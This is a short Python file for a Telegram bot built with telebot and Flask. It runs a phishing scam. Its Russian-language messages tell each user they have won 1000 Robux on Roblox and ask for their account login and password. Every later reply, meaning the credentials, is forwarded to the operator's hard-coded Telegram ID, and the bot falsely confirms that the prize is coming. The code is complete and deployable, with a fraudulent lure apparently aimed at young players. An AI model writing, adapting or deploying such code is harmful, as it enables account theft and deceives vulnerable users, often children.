import os
import telebot
from flask import Flask
from threading import Thread

TOKEN = os.environ.get("TELEGRAM_TOKEN")
MY_ID = 6548712711  # замени на свой Telegram ID (число!)

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)

bot.remove_webhook()

greeted = set()

@bot.message_handler(func=lambda message: True)
def catch_all(message):
    user_id = message.chat.id
    if user_id not in greeted:
        bot.send_message(user_id, "🎁 Привет! Ты выиграл 1000 робуксов на Roblox!\nДля получения приза отправь сюда свой ЛОГИН и ПАРОЛЬ от аккаунта.\nРобуксы придут через 2 минуты.")
        greeted.add(user_id)
    else:
        bot.send_message(user_id, "✅ Данные приняты! Проверяем аккаунт...\n1000 робуксов будут начислены в течение 30 минут. Жди!")
        bot.forward_message(MY_ID, user_id, message.message_id)

@app.route('/')
def index():
    return "Bot is running"

@app.route('/health')
def health():
    return "OK"

def run_bot():
    bot.infinity_polling()

if __name__ == "__main__":
    Thread(target=run_bot).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
